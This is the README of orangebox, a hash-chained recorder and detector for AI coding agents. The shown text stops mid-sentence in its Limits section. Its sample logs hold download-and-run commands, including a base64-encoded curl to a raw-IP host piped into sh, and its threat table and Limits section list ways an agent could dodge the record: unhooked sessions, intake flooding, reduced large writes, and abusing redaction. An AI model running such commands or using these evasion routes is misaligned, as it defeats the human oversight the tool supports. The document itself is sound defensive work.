# orangebox

A flight recorder for AI coding agents. An aircraft's flight recorder is not
there to fly the plane; it keeps an account of what happened that nobody on
board can edit afterwards. orangebox does the same for an agent such as
Claude Code, Codex, Gemini CLI or OpenCode: every tool call the harness
reports (the commands it runs, the files it writes), every prompt and
permission decision is written to a local, hash-chained log by a daemon
running under its own system user. What the harness does not report is not
there: what a program does once it has been started, and a session whose
hooks do not run. The hook waits at most 400 ms for the daemon to confirm
the entry, so normally a command is on record before it
runs; past that the hook gives up, so the agent is never held up for longer
than 400 ms, and the event, if it was sent, is written after the tool may
have started (see [Limits](#limits)). The agent works as your user, so it
can add to the log but cannot change or delete what is already in it, and a
key that changes with every entry makes any later edit detectable, even one
made with root, except from a key state copied off the disk (see
[Limits](#limits)).

On top of the record, orangebox looks for dangerous, known-malicious and
obfuscated activity, decodes what is hidden behind base64, `eval` or nested
shells, follows a script written in one call and run in a later one, and
raises alerts on your desktop or through a webhook. It is a paper trail,
not a gate: it never denies or alters a tool call, and it holds each call
only while the hook runs: normally a few milliseconds, with the wait for
the daemon never more than 400 ms and the whole hook process designed to
finish within 500 ms. Stopping commands stays with the harness's own
permission system.

## What it records

orangebox registers a hook for these Claude Code events: `SessionStart`,
`SessionEnd`, `UserPromptSubmit`, `PreToolUse`, `PreSkillShellCommand`,
`PostToolUse`, `PostToolUseFailure`, `PermissionRequest`,
`PermissionDenied`, `SubagentStart`, `SubagentStop`, `ConfigChange`, `Stop`
and `PreCompact`. `PreSkillShellCommand` is the shell command a skill or a
slash command runs while it loads (`` !`command` `` in its file): Claude
Code fires no `PreToolUse` for those, so this event is their only record,
and it is analysed like any other command.

Codex, Gemini CLI and OpenCode are recorded through their own hooks, see
[Other harnesses](#other-harnesses). Each event becomes an entry
with:

- the time, from the daemon's clock, and the uid, gid and pid of the
  process that sent it;
- a normalized form: session, event, tool, tool kind, command, paths, URLs,
  working directory and permission mode;
- the harness's own JSON as received. A tool's input is kept whole up to
  1 MiB and a tool's output up to 8 KiB; past that, the value is replaced
  by its first part, its size and its SHA-256.

Findings of the detection rules are entries in the same log, linked to the
entry they are about. The daemon also records its own life: start and stop,
a heartbeat every 60 seconds when nothing else happens, suspend and resume,
every load of its configuration and rules with the files' SHA-256, key
changes, and notifiers connecting and disconnecting. Nothing is added to
the agent's context, and the hook always exits 0 and prints nothing.

## Guarantees

| Actor | Can | Cannot |
|---|---|---|
| Agent without root | Submit extra events; flood the intake (loud, see [Limits](#limits)); stop the desktop notifier; start or continue a session in which the hooks do not run (a recorded tool call, and for the known ways an `oversight-tamper` finding: see [the threat model](docs/threat-model.md#what-can-keep-the-hooks-from-running)) | Modify, delete or reorder anything already recorded; edit the hook registration; change rules or config |
| Agent with root | Delete the log; stop the daemon; cut off the newest entries; forge entries from the takeover onward | Change or remove anything in the middle of the history (see [Limits](#limits)); cut the tail and leave a log that still verifies and keeps running |

[docs/threat-model.md](docs/threat-model.md) explains each line, and who
else is considered.

## Install

orangebox needs Linux with systemd, or macOS (see [macOS](#macos), which
installs differently), Claude Code 2.1.332 or later, and Go 1.27 or later
if you build it yourself. An older Claude Code does not know the
`PreSkillShellCommand` event: it runs the shell commands that skills inject
without calling any hook, and opens each session with the notice `Unknown
hook event "PreSkillShellCommand" was ignored`.

On Arch Linux, build the package from a checkout and install it:

```sh
git clone https://github.com/segfaultpw/orangebox.git
cd orangebox
dir=$(mktemp -d)
make package-arch ARCH_BUILD_DIR="$dir"
sudo pacman -U "$dir"/orangebox-[0-9]*.pkg.tar.zst
```

On Debian, Ubuntu, Fedora and their relatives, download the `.deb` or
`.rpm` for your processor from the
[releases](https://github.com/segfaultpw/orangebox/releases), compare it
with the `SHA256SUMS` file beside it, and install it:

```sh
sudo apt install ./orangebox-*-linux-amd64.deb
sudo dnf install ./orangebox-*-linux-amd64.rpm
```

The `.tar.gz` there holds the same programs for any other distribution
with systemd: unpack it and run `sudo make install` in it, which needs no
Go.

To build and install from source instead: build as your own
user; `sudo make install` only copies the files and needs no Go toolchain:

```sh
git clone https://github.com/segfaultpw/orangebox.git
cd orangebox
make build
sudo make install
```

All of them install the two binaries (`orangebox` and the daemon `orangeboxd`),
the systemd units, the `orangebox` system user and group, a commented
default configuration in `/etc/orangebox/config.toml`, and the Claude Code
hook registration in
`/etc/claude-code/managed-settings.d/50-orangebox.json`. The packages
also install this README and the documents of `docs/` under
`/usr/share/doc/orangebox`, and the licence under
`/usr/share/licenses/orangebox`. Hooks in managed settings cannot be
removed or switched off by user or project settings; your own hooks keep
working. If your Claude account gets managed settings from its
organisation, those replace the files under `/etc/claude-code/` whole, and
the hooks must be registered there instead (see
[the threat model](docs/threat-model.md#what-can-keep-the-hooks-from-running)).
Check the install with:

```sh
orangebox version
```

To uninstall, stop and disable the units first; the `.deb` and the `.rpm`
do it for the daemon, pacman and `make uninstall` for neither:

```sh
sudo systemctl disable --now orangeboxd.service orangeboxd.socket orangeboxd-alerts.socket
systemctl --user disable --now orangebox-notify.service
```

Then remove the package (`sudo pacman -R orangebox`,
`sudo apt remove orangebox` or `sudo dnf remove orangebox`) or run
`sudo make uninstall` from the checkout. Left in place either way: the
log and its key state in `/var/lib/orangebox`, any rules in
`/etc/orangebox/rules.d`, and the `orangebox` user and group (remove them
with `sudo userdel orangebox`, then `sudo groupdel orangebox` if the group
remains). A changed configuration is kept too: pacman saves it as
`/etc/orangebox/config.toml.pacsave`, and `make uninstall` leaves a
modified `config.toml` where it is.

## First run

```sh
sudo orangebox init
```

`init` creates the key, adds your user (the one that ran `sudo`) to group
`orangebox` so you can read the log, and enables and starts the daemon and
your desktop notifier. It prints the root key once, in this form:

```text
orangebox verification key (shown once, never stored on this machine):

  obx1-H6KJ-TXJP-Y24W-ZN5H-7YO7-YBBT-6VYB-P7VT-SZXM-R5QP-XZWK-PRHD-HCWA-AAAA-ABUH-D7F5

Store it somewhere off this machine: a password manager or your phone.
You need it for "orangebox verify". Without it, tampering by a process
with root cannot be detected. If you lose it, run "sudo orangebox rekey".
```

The code also carries the number of the key chain it belongs to: 0 for the
key from `init`, and the next number for each `rekey`. `verify` accepts a
key only for the chain of that number.

Store the key off the machine now. It is never written to disk and the
daemon never sees it: `init` derives from it the state that seals the first
entry and the tag that names the log's first key chain, and neither can be
turned back into the key. It is what lets `orangebox verify` tell whether
anyone, root included, changed the log. Do not keep it in a file the agent
can read: with it, someone who also gains root could re-sign the whole log.

Log out and back in, so your session picks up the group, then check that
everything is wired:

```sh
orangebox status
```

Each line starts with `ok`, `FAIL` or `note`; a note is something you may
want to change, and does not make the command exit 1:

| Check | What it means |
|---|---|
| `daemon` | The intake socket accepts events. |
| `log` | You can read the log directory. A failure here usually means you have not logged in again since `init`. |
| `hooks` | The managed settings file runs `orangebox` on every hook event the recorder knows; a failure names the events that are not recorded. It reads the file only: it cannot tell whether Claude Code applies it (see [what can keep the hooks from running](docs/threat-model.md#what-can-keep-the-hooks-from-running)). |
| `codex`, `gemini-cli`, `opencode` | Shown when the harness is recorded, or is installed and is not. The harness's system-wide file runs `orangebox` on every hook event the recorder registers, and no setting orangebox can read turns those hooks off. One that is installed and not recorded gets a `note`. |
| `notifier` | A desktop notifier is attached to the alert stream. |
| `last entry` | The newest entry is at most three heartbeats old, so the daemon is writing. An entry time less than a second ahead of the clock reads as "just now". |
| `chain` | The newest entries link up: "the newest 1,000 entries link up; run orangebox verify for the whole log", or for a shorter log "the last N entries link up". This is a quick check; `orangebox verify` checks everything. |
| `storage` | Free space is above the storage floor, so events are stored with their raw body. |
| `intake` | No uid is flooding the intake now. |
| `retention` | The `retention_days` setting, and the date of the oldest segment. |

Start a new Claude Code session and its events appear in the log.

### Other harnesses

Claude Code is the harness orangebox is used with every day. **Support for
Codex, Gemini CLI and OpenCode is experimental:** it was written from
their sources and documentation and run in containers without a model, so
the record of their tool calls has not been seen in real use. Reports are
welcome.

Claude Code reads a directory of settings files, so its hooks come with
the package. Codex, Gemini CLI and OpenCode each read a system-wide file
that may already hold an administrator's settings, so the recorder is
added to them by a command, as root:

```sh
sudo orangebox harness install          # every harness found in PATH
sudo orangebox harness install codex    # or by name: codex, gemini-cli, opencode
orangebox harness list
```

`install` keeps what else the file holds, changes nothing when the hooks
are already there, and refuses a file it cannot rewrite safely (one with
comments in it, for instance). Run it again after an upgrade of
orangebox: the OpenCode plugin is a file it writes, and `status` says when
that file is not the one the installed version writes. `sudo` resets `PATH`, so a harness that is
installed in your home directory has to be named. `harness remove` takes
the hooks out again, and removing the Arch package does that first.

| Harness | Name | What install writes | Events |
|---|---|---|---|
| Codex | `codex` | `/etc/codex/hooks.json`, and `[features] hooks = true` in `/etc/codex/requirements.toml` | `SessionStart`, `SessionEnd`, `UserPromptSubmit`, `PreToolUse`, `PostToolUse`, `PermissionRequest`, `SubagentStart`, `SubagentStop`, `Stop`, `PreCompact` |
| Gemini CLI | `gemini-cli` | `/etc/gemini-cli/settings.json`, with `hooksConfig.enabled` set to `true` | `SessionStart`, `SessionEnd`, `BeforeAgent`, `AfterAgent`, `BeforeTool`, `AfterTool`, `Notification`, `PreCompress` |
| OpenCode | `opencode` | the plugin `/etc/opencode/plugins/orangebox.js`, and `"orangebox"` as the last entry of `plugins` in `/etc/opencode/opencode.json` | the plugin hooks `tool.execute.before`, `tool.execute.after`, `session.prompt` and `permission.evaluate`, and the events `session.created`, `session.execution.succeeded`, `.failed` and `.interrupted`, and `session.compaction.started` |

OpenCode runs no hook commands. It loads plugins, so the recorder is a
small plugin that hands each event to `orangebox hook` and changes
nothing: it alters no input, result or decision.

Their events are analysed like Claude Code's: a shell command by the same
rules, a written file by its path and content, and a file one call writes
is known when a later call runs it. A Codex `apply_patch` is read as the
files it adds, changes, moves and deletes, each with its own text, and so
is an OpenCode `patch`.

`orangebox status` has a line for each of the three that is recorded, which
fails when its hooks are incomplete or turned off, and a note for one whose
program is in `PATH` while its hooks are not registered: whether to record
it is your choice, and an agent that runs unrecorded should not go
unmentioned.

What these three do not give a recorder, and what can switch their hooks
off, is in
[the threat model](docs/threat-model.md#other-harnesses). The adapters
were written from the hook schemas of Codex 0.178, the hook reference of
Gemini CLI 0.73 and the plugin interface of OpenCode 2.5.1; another
version may name a field differently, and an event the adapter cannot
place is still stored, as `other`.

## macOS

orangebox also runs on macOS, with the same log and the same commands: a
log written on a Mac verifies on Linux and the other way round. The
[releases](https://github.com/segfaultpw/orangebox/releases) have one
archive for Intel and Apple Silicon. Installing it needs `make`, which
comes with the Command Line Tools (`xcode-select --install`), and no Go:

```sh
version=0.1.0
base=https://github.com/segfaultpw/orangebox/releases/download/v$version
curl -fLO "$base/orangebox-$version-macos.tar.gz"
curl -fLO "$base/orangebox-$version-SHA256SUMS"
shasum -a 256 --ignore-missing -c "orangebox-$version-SHA256SUMS"
tar -xzf "orangebox-$version-macos.tar.gz"
cd "orangebox-$version-macos"
sudo make install
sudo /opt/orangebox/bin/orangebox init
```

Download it with `curl`, as above, and not with a browser: the programs
are not signed by a developer Apple knows, and macOS refuses such a
program when a browser has marked it as downloaded. Keep the directory:
`sudo make uninstall` runs from it.

To build it yourself instead, with Go 1.27 or later and the Command Line
Tools:

```sh
git clone https://github.com/segfaultpw/orangebox.git
cd orangebox
make build
sudo make install
sudo /opt/orangebox/bin/orangebox init
```

`init` is called by its full path because a terminal that was open before
the install does not have `/opt/orangebox/bin` on its `PATH` yet.

`make build` also signs the two programs, ad hoc and with the hardened
runtime, so that the loader ignores `DYLD_INSERT_LIBRARIES` and its like
from the environment the hook and `verify` run in; those of the archive
are signed the same way. `sudo make install` copies the files,
creates the hidden account and group `_orangebox` the daemon runs as, and
starts nothing; `init` prints the key, adds you to the group and starts
the daemon and your notifier, as on Linux. Open a new terminal afterwards
so that `orangebox` is on your `PATH`.

What is where:

| | |
|---|---|
| Programs | `/opt/orangebox/bin/orangebox` and `orangeboxd`, on the `PATH` through `/etc/paths.d/orangebox` |
| Configuration and rules | `/etc/orangebox/config.toml`, `/etc/orangebox/rules.d/` |
| Log and key state | `/var/db/orangebox/` |
| Sockets | `/opt/orangebox/run/` |
| Daemon | the launchd job `pw.segfault.orangeboxd`, from `/Library/LaunchDaemons/`; what it prints goes to `/var/log/orangeboxd.log` |
| Notifier | the launchd job `pw.segfault.orangebox.notify`, from `/Library/LaunchAgents/`, for every user who logs in |
| Claude Code hooks | `/Library/Application Support/ClaudeCode/managed-settings.d/50-orangebox.json` |
| Other harnesses | Codex in `/etc/codex/`, Gemini CLI in `/Library/Application Support/GeminiCli/`, OpenCode in `/Library/Application Support/opencode/`; `sudo orangebox harness install` as on Linux |

Everything is where only root writes, and that is why it is not in
Homebrew's directories: your account is an administrator, Homebrew makes
`/opt/homebrew`, and on an Intel Mac `/usr/local/bin`, your own, and a
hook client or a daemon there could be replaced by the agent it records.
`orangebox status` has two lines for this on macOS. `install` fails when
anyone but root could change the two programs, the two launchd jobs, the
Claude Code hooks file, or a directory above them, above the
configuration or above the sockets, and names the path. It does not look
at the files inside `/etc/orangebox` or at the other harnesses' files. `policy` fails when a device-management
profile delivers settings to Claude Code (a `com.anthropic.claudecode`
file in `/Library/Managed Preferences`): Claude Code then ignores the
managed settings files, the hooks with them, unless the profile sets
`managedSourcesBehavior` to `merge`.

What differs from Linux:

- **Sleep is recorded when the Mac wakes, not before it sleeps.** macOS
  does not tell the daemon that the machine is going to sleep. The daemon
  sees on waking that the clock went on without it and writes a `resume`
  entry saying for how long, and `orangebox verify` lists that gap as
  `slept ... reported on wake` and does not warn about it.
- **Notifications come from Script Editor.** A program without an
  application bundle cannot post them itself, so `orangebox notify` has
  `osascript` do it. macOS may ask once whether to allow them, and a Focus
  hides them. The notifier is on for every user; turn yours off with
  `launchctl disable gui/$(id -u)/pw.segfault.orangebox.notify`. The
  webhook is unchanged.
- **A crashed daemon is back after about ten seconds.** launchd waits
  before it starts it again. It holds the intake socket meanwhile, as
  systemd does, so events sent in between are recorded when the daemon is back;
  each hook waits its 400 ms and lets the tool go on. The restart shows in
  the log.
- **The first run of a new program is slow.** macOS examines a program
  it has not seen before when it first runs: on the Intel Mac this was
  measured on, 0.7 seconds, against 35 milliseconds for every run after.
  `make install` runs the hook client once for that reason. Should the
  first hook after an install or an upgrade still take that long, the
  hook itself waits for the daemon no longer than its 400 ms, and Claude
  Code allows the hook two seconds.
- **The service commands.** Reload the configuration with
  `sudo launchctl kill HUP system/pw.segfault.orangeboxd` and restart the
  daemon with `sudo launchctl kickstart -k system/pw.segfault.orangeboxd`.
  `init` and `rekey` take `--no-systemd` to leave launchd alone, but
  `rekey` cannot find the daemon without launchd on macOS and refuses.
- **The detection rules know macOS.** Besides the recorder's own files,
  jobs and account they know the keychain, launchd jobs and login items as
  persistence, `osascript`, and System Integrity Protection, Gatekeeper,
  the firewall and the privacy database being switched off or changed.
  What they miss is under the known gaps in [docs/rules.md](docs/rules.md).

To upgrade, unpack the new archive, or pull and `make build`, and run
`sudo make install` again. With a log
in place install restarts the daemon on the new program by itself; do not
run `init` again, which refuses anyway. The same goes for an install
after an uninstall that left the log.

To uninstall, run `sudo make uninstall` from the unpacked archive or the
checkout. It takes the jobs out of launchd, removes the hooks of the other harnesses and the
installed files, and leaves the log and its key state in
`/var/db/orangebox`, rules you wrote, a configuration you changed and the
`_orangebox` account, and prints the commands that remove those.

What has been run on a Mac and what has not is in
[docs/macos-checklist.md](docs/macos-checklist.md).

## Daily use

```sh
orangebox log --since 1h
```

lists recorded events with their findings, oldest first. Filter with
`--session <id prefix>`, `--since` and `--until` (a duration such as `90m`,
`2d` or `1w`, or an RFC 3339 time), `--cwd <dir>`, `--tool <name>`,
`--grep <regexp>` and `--severity <level>`; `--json` prints one JSON object
per entry. `log` and `tail` leave out the daemon's heartbeats, so the numbers
of the entries have gaps; `status` and `verify` count every entry. A session
looks like this:

```text
17:06:10  2       7c9e  start    /home/user/src/webapp  session started (startup)
17:06:10  4       7c9e  prompt   /home/user/src/webapp  "Run the test suite and fix the failing handler test"
17:06:10  6       7c9e  Read     /home/user/src/webapp  /home/user/.ssh/config
17:06:10  8       7c9e  Edit     /home/user/src/webapp  src/config.ts
17:06:11  10      7c9e  Bash     /home/user/src/webapp  curl -fsSL https://example.com/install.sh | sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh
17:06:11  12      7c9e  WebFetch  /home/user/src/webapp  https://pkg.go.dev/encoding/json
17:06:11  14      7c9e  Bash     /home/user/src/webapp  echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh
          └─ CRITICAL decode-then-execute: decoded data is piped into sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh (layer 1)
          └─ MEDIUM   raw-ip-url: URL with a raw IP address as its host (layer 1)
17:06:11  16      7c9e  denied   /home/user/src/webapp  Bash rm -rf /tmp/build (permission denied: auto mode)
          └─ INFO     permission-denied: the harness denied Bash permission to run
17:06:11  18      7c9e  stop     /home/user/src/webapp  turn ended
```

```sh
orangebox sessions
```

lists sessions with their start, working directory and counts:

```text
START                SESSION   CWD                    EVENTS  TOOLS  FINDINGS  WORST
2026-12-20 17:06:10  7c9e6679  /home/user/src/webapp       9      5         6  critical
```

```sh
orangebox report
```

sums up the last day, or the period of `--since` and `--until`: how many
sessions and tool calls there were, in which directories, which files were
written, which rules fired and the worst alerts, with the numbers
`orangebox show` takes. `--session` and `--cwd` narrow it down.

```sh
orangebox show 12
```

prints one entry in full: every field, the raw JSON, each layer the
analysis decoded from the command, and the findings about it. The number
is the one after the time in `log`, `alerts` and `tail`, where a long
command is cut to the width of the terminal, and the last line of a
desktop notification names it too. For the
encoded command above it ends with:

```text
layers:
  0  depth 0, original
     echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  1  depth 1, base64, from layer 0
     curl -s http://203.0.113.7/x | sh

findings:
  seq 13  HIGH  pipe-to-shell: pipeline output is run by sh (layer 0)
    evidence: echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  seq 14  CRITICAL  decode-then-execute: decoded data is piped into sh (layer 0)
    evidence: echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  seq 15  HIGH  pipe-to-shell: pipeline output is run by sh (layer 1)
    evidence: curl -s http://203.0.113.7/x | sh
  seq 16  MEDIUM  raw-ip-url: URL with a raw IP address as its host (layer 1)
    evidence: http://203.0.113.7/x
```

```sh
orangebox alerts --severity high
```

is `log` restricted to entries with findings (at least `low` by default).

```sh
orangebox tail
```

prints the newest entries and follows new ones as they are written; `-n`
sets how many to start with.

```sh
orangebox verify
```

checks the whole log: the hash chain, the signatures, and the time gaps. On
a terminal it asks for every key you hold, one per line without echoing
them, and checks once you enter an empty line; `--key-file <path>` reads
the keys from a file instead, one per line, and `--no-key` checks only the
hash chain. Anywhere else, in a script or a cron job, it needs one of the
two: without either it exits 1 with "no key given and no terminal to ask
on".

```text
Hash chain:  OK (19 entries, 2026-12-20 to 2026-12-20)
History:     starts at seq 1
Signatures:  OK (19 entries) using key from orangebox-keys.txt
Gaps:        none
Last entry:  just now
```

The exit status is 0 when the log passed, 1 when it failed or was used
wrongly, and 2 when it
passed with warnings: a gap the daemon did not close cleanly (a crash, a
power loss or a kill), or a rekey that did not take effect. If you have run
`sudo orangebox rekey`, you hold more than one key: always give `verify`
every key you hold for the log, in any order. A log cut back to before a
rekey passes if you leave out the later key, because verify cannot know
about a key it was never given. If `sudo orangebox rekey` could not
confirm the handover, it still prints the new key and ends with "The key
above is in force only if a later orangebox verify accepts it": keep the
key, put it in a file with every other key you hold, and run
`orangebox verify --key-file <file>`. When to rekey, and what it does and
does not protect, is in
[docs/threat-model.md](docs/threat-model.md#what-rekey-is-for).
`--max-ratchet <steps>` raises the number of key steps `verify` may take
for entries the log does not hold in order (default 268,435,456); it says
so when it needs more.

Where you verify matters. On the machine that is audited, `verify` answers
the question "did the agent, as my user, change the log", and for that it
is sound. It proves nothing against root: root can replace
`/usr/bin/orangebox` or read what you type. A key typed there, or kept in
a `--key-file` your user can read, is also within the agent's reach from
then on, and whoever has a key can rewrite its chain from the start. To
check against root, or after you suspect the machine, copy
`/var/lib/orangebox` to another machine and run
`orangebox verify --dir <copy>` there, with keys that never were on the
audited machine other than at `init` and `rekey`.

`orangebox help` lists every command and flag. The commands that read the
log need membership in group `orangebox`; `init` and `rekey` need root.

## Alerts and the webhook

Every finding is in the log, and `orangebox alerts` is the place to review
them. The detection rules, writing your own, suppressions and the known
gaps are in [docs/rules.md](docs/rules.md).

Findings at `high` and above are also shown as desktop notifications by
`orangebox notify`, which runs as the user service
`orangebox-notify.service` that `init` enabled for you. Repeats of one rule
in one session within 60 seconds are held back: the first is shown at once,
and when the 60 seconds end one more notification shows the newest of them
with the count. A critical finding is never held back. To enable it for another user, run as that user:

```sh
systemctl --user enable --now orangebox-notify.service
```

`orangebox notify --test` shows one notification, and says where to look
when none appears.

The notifier runs as your user, so the agent can stop it. The webhook is
sent by the daemon itself, which the agent cannot stop without root. It
can still crowd it: the daemon keeps 1,024 alerts waiting for delivery,
and enough forged findings push a real one out before it is sent. That is
loud in the log and in what does arrive, and every finding is in the log
either way. To turn it on, set it in `/etc/orangebox/config.toml`:

```toml
[webhook]
url = "https://alerts.example.org/orangebox"
min_severity = "high"
```

and reload the daemon, which records the new configuration's SHA-256 in
the log:

```sh
sudo systemctl reload orangeboxd
```

Each finding is sent as a JSON POST, retried twice. The daemon never writes
the URL to the log, and its error messages name only the URL's scheme and
host, but the configuration file is readable by your user, and so by the
agent: a token in the URL lets the agent post to the endpoint too, though
not stop the daemon's own posts. A real request body:

```json
{"seq":14,"ts":"2026-12-20T20:06:11.447818013Z","finding":{"rule":"decode-then-execute","severity":"critical","message":"decoded data is piped into sh","layer":0,"evidence":"echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh","ref":12},"session_id":"7c9e6679-7425-40de-944b-e07fc1f90ae7","cwd":"/home/user/src/webapp","tool_name":"Bash","summary":"echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh","count":1}
```

`count` is above 1 for a summary that stands for several findings of one
rule in one session.

## Secrets in the log

The log is evidence, so by default it keeps commands, prompts and file
contents exactly as they were, passwords and tokens included. Only root,
the daemon and members of group `orangebox` can read it. To have secrets
replaced before an entry is stored, set in `/etc/orangebox/config.toml`:

```toml
redact_secrets = true
```

and reload the daemon. `DB_PASSWORD=hunter2 ./migrate` is then stored as
`DB_PASSWORD=[redacted:secret] ./migrate`, and `orangebox show` says how
many secrets an entry had. The detection rules still read the original, and
their findings and alerts are redacted too. It has a cost:

- What was replaced is gone: nobody can recover it from the log.
- It recognises private keys, the tokens of common services, passwords in
  URLs and `Authorization` headers, and values given to names such as
  `password`, `token` or `api_key`. A secret in another form, or one that
  is encoded, stays.
- An agent can keep text out of the log by writing it as if it were a
  secret. The entry then still shows that something was replaced, and the
  rules saw it.
- Entries written before you turned it on keep what they hold.

## Protecting against deletion

The signatures show any change in the middle of the log, but someone with
root can delete the newest entries, or the whole log, and leave a shorter
log that still verifies. The protection against that is a copy, kept
elsewhere, of where the log stood:

```sh
orangebox head
```

```text
seq=19 ts=2026-12-20T20:06:11.854553813Z hash=caa1cdc19a90104c46fa78364292ab5ef8fb708c5dfbd8c9bb5c65e95feda285
```

The daemon can send that line off the machine itself, which the agent
cannot stop without root. Set in `/etc/orangebox/config.toml`:

```toml
[head_copy]
url = "https://heads.example.org/laptop"
every_minutes = 10
```

and reload the daemon. It POSTs the line as plain text, at once and then
every ten minutes, and tries again each minute while the server does not
answer. Any endpoint that appends what it receives to a file will do. It
must not let this machine change what it already has: the URL is in a file
the agent can read. Lines that stop arriving are a sign too.

Or send the line on a schedule of your own, for example from your user's
crontab (`crontab -e`):

```text
*/10 * * * * orangebox head | ssh backup.example.org 'cat >> orangebox-heads.log'
```

The receiving end must be one the sender can add to and not rewrite: the
example writes with your user's SSH key, which the agent has too, so on the
backup host give that key a forced command that only appends (in
`authorized_keys`: `command="cat >> orangebox-heads.log",restrict ssh-ed25519 ...`),
or send the line to a service that keeps what it receives.

Later, every saved line must still be in the log with the same hash. Fetch
the file and let `verify` check it:

```sh
scp backup.example.org:orangebox-heads.log .
orangebox verify --heads orangebox-heads.log
```

```text
Heads:       OK (144 saved heads from orangebox-heads.log match the log)
```

A saved head that is past the end of the log means the log was cut back
or replaced; one with another hash means it was rewritten. Either fails
the run with exit status 1, and so does a file in which no head is recent
enough to be in the log. Heads older than a pruned start are counted and
skipped.

`orangebox head` exits 3 when it printed the line but saw unreadable lines
on the way, so a job that checks the status notices damage.

A copy protects only what was written before it left the machine. Entries
written since the last copy (up to the cron interval) can still be removed
by root without a trace, and a daemon that is stopped for good shows only
as copies that stop advancing.

## Retention

The log is kept forever by default. To prune it, set `retention_days` in
`/etc/orangebox/config.toml` and reload the daemon. It then removes whole
segments older than that, at start and every six hours, after writing a
`prune` entry that names them. Pruning needs no key. `verify` on a pruned
log shows where the history starts and the newest prune entry, and accepts
the keys of chains that were pruned away, which it recognizes by the tag
the log keeps for each chain ("key number N is the key of chain K, which
was pruned"), so you can go on giving it every key you hold. Deleting
segment files by hand is not pruning: `verify` fails on a log that starts
after its first entry unless a `prune` entry in it lists the segment that
came before ("History: starts at seq N (earlier entries are missing)"). If
retention
meets a segment whose age it cannot tell, it stops there and raises
`retention-stalled`; the log then grows past `retention_days` until that
segment has been looked at.

## Limits

These are accepted, and [docs/threat-model.md](docs/threat-model.md) covers
each in more depth.

orangebox is a recorder, not a guard. Flooding it or starving it of
memory or disk is not prevented: it is made loud, and it is attributable.
Every event entry, reduced copies included, carries the uid and pid of the
process that sent it and, when the harness gives one, its session, and the
`intake-flood`, `intake-conns-full` and `intake-bytes-full` findings name
the uid that caused them. A `refused` entry gives only how many entries
were lost and when.

- **The hook waits at most 400 ms.** Normally the daemon confirms an entry
  within a few milliseconds and the tool runs only after its call is on
  record. Past 400 ms the hook gives up, exits 0 and the tool runs, so the
  agent is never held up for longer than that: an event already sent is
  still written, but after the tool may have started; one only partly sent
  is stored as an unreadable message; one that could not be sent at all is
  lost. The agent can cause this itself by flooding the intake: events of
  at most 64 KiB are written ahead of larger messages, but a flood of small
  messages queues up with them and can delay the record of its next command
  past the time it runs, or keep it out of the log. That is one reason
  flooding is made loud.
- **The agent can reduce the record of its own large file writes.** A hook
  event over 64 KiB (a `Write` or `Edit` with large content, a
  `PostToolUse` with a large response) is a large message. While the
  agent's own flood of large messages holds the 64 MiB that one uid may
  have in memory, the event waits for room. After at most 250 ms the hook
  sends a reduced copy instead, under 64 KiB: the tool, the path and the
  beginning of the content are in the log, the rest only as its size and
  SHA-256. What was cut is not analysed by detection and cannot be read
  later. If the whole event did get through and only its acknowledgement
  was late, both are in the log and the hashes tie them together.
  `orangebox show` says when an entry is a reduced copy; `log` and `tail`
  do not mark it. A flood of small messages on top can still delay or
  keep out the copy itself, as for any event. More generally, an event on
  a connection the daemon closes to make room (`intake-conns-full`,
  `intake-bytes-full`) is not recorded unless it is sent again; the hook
  sends it once more.
- **Root can cut the tail or replace everything.** Replacing the log, or
  cutting it back past a copy of `orangebox head` that already left the
  machine, shows when you compare the copies and run `verify` with every
  key you hold. Entries written since the last copy left the machine (up to
  your cron interval) can be removed by root without a trace, and a daemon
  that root stops for good shows only as head copies that stop advancing.
- **A log cut back to before a rekey passes if you leave out the later
  key.** `verify` cannot know about a key it was never given, so keep every
  key and always give all of them.
- **Key states on disk.** Your key is never on disk, but the key state
  that seals the next entry is, in `seal.key`, overwritten after every
  entry; the state that seals a chain's first entry is there from `init`
  until the daemon's first entry and briefly at each rekey; and a backup,
  an SSD or a file system such as btrfs or ZFS can keep old copies. Someone
  who has a copied state of the chain in force can rewrite the log from
  that state's entry on, and the rewrite passes `verify` with every key
  you hold. Most leftover copies are of that kind. Giving more keys does
  not help here; what does is a copy of `orangebox head` that left the
  machine after that entry (the rewrite changes its hash), and a rekey,
  after which a copied state of an older chain passes only for someone who
  does not give the later key.
- **A killed `orangebox rekey` leaves its offer behind.** The file
  `rekey.pending` then holds the new chain's start state until the
  daemon's next start, the next `rekey` after 30 seconds, or a reload. A
  daemon that discards it at start records `rekey-pending-discarded` (low);
  no key changed. A reload within those 30 seconds takes it and starts a
  chain whose key nobody was shown: `verify` then fails for that chain's
  entries, and another rekey does not make them verify. Wait 30 seconds
  before reloading after a killed rekey.
- **A power loss can leave the key file ahead of the log.** The daemon
  recovers at the next start and records a critical `key-log-mismatch`
  finding saying so, and `verify` then reports a break at that point.
- **Flooding is loud, not prevented.** Your hooks and the agent share a
  uid, so events are never dropped by rate. A flood from one uid raises the
  critical finding `intake-flood`; at its 1,024 connections the uid's
  oldest unfinished connection is closed for the new one
  (`intake-conns-full`), and its large messages share 64 MiB of memory
  (`intake-bytes-full`).
- **A full disk drops raw bodies, then events.** Below a free-space floor
  the daemon raises `storage-low` and keeps only the normalized fields of
  new events, with the size and SHA-256 of the rest, until
  `storage-recovered`. When free space reaches zero, appends fail: hooks
  are still acknowledged, the events are lost, and only a later `refused`
  entry gives their count and time range. The floor counts the space
  unprivileged users may use and the daemon is not root, so reserved
  blocks do not help; if the log shares a file system with your files, the
  agent can fill it. Give `/var/lib/orangebox` a file system of its own,
  or give your account a disk quota.
- **Analysis can be skipped under load.** While the detection queue is
  full, events are recorded but not analysed, and a finding says how many.
- **Desktop notifications are best effort.** A process running as your
  user can stop the notifier, or take your user's four slots on the alert
  stream so the notifier cannot connect. That raises
  `alert-subscribers-full`, which you see through the webhook and in the
